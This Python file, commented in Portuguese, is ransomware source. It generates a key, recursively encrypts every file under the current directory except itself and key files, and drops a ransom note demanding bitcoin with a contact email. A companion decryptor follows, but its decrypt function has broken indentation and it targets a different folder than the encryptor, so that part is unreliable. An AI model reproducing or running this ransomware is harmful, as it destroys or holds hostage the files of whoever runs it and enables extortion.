from cryptography.fernet import Fernet
import os

# 1 - GERAR CHAVE DE CRIPTOGRAFIA
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

def carregar_chave():
    return open("chave.key", "rb").read()

# 2 - CRIPTOGRAFAR OS ARQUIVOS
def criptografar_arquivos(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 3 - ENCONTRAR OS ARQUIVOS
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# 4 - MENSAGEM DE RESGATE
def criar_mensagem_resgate():
    with open('LEIA PARA DESCRITOGRAFAR.txt', 'w') as f:
        f.write("SEUS ARQUIVOS FORAM CRIPTOGRAFADOS\n")
        f.write("PARA DESCRIPTOGRAFAR BASTA PAGAR 10000 BITCOIN\n")
        f.write("EMAIL PARA CONTATO: hacker@hacker.com\n")

# 5 - EXECUTAR O RANSOMWARE
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos(".")
    for arquivo in arquivos:
        criptografar_arquivos(arquivo, chave)
    criar_mensagem_resgate()
    print("SEUS ARQUIVOS FORAM CRIPTOGRAFADOS")

if __name__ == "__main__":
    main()

#6 - PARA EXECUTAR COLOQUE NO TERMINAL PYTHON.PY
#7 - DESCRIPTOGRAFAR, CRIAREMOS UM ARQUIVO EM PY
from cryptography.fernet import Fernet
import os

def  carregar_chave():
    return open("chave.key", "rb").read()

def descryptografar_arquivos(arquivo, chave):
f =  Fernet(chave)
with open(arquivo, "rb") as file:
    dados = file.read()
    dados_descriptados = f.decrypt(dados)
with  open(arquivo, "wb") as file:
    file.write(dados_descriptados)
    
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
         for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
     chave = carregar_chave()
     arquivos = encontrar_arquivos("teste_files")
     for arquivo in arquivos:
        descryptografar_arquivos(arquivo, chave)
        print("SEUS ARQUIVOS FORAM DESCRIPTOGRAFADOS")

if __name__ == "__main__":
     main()
    
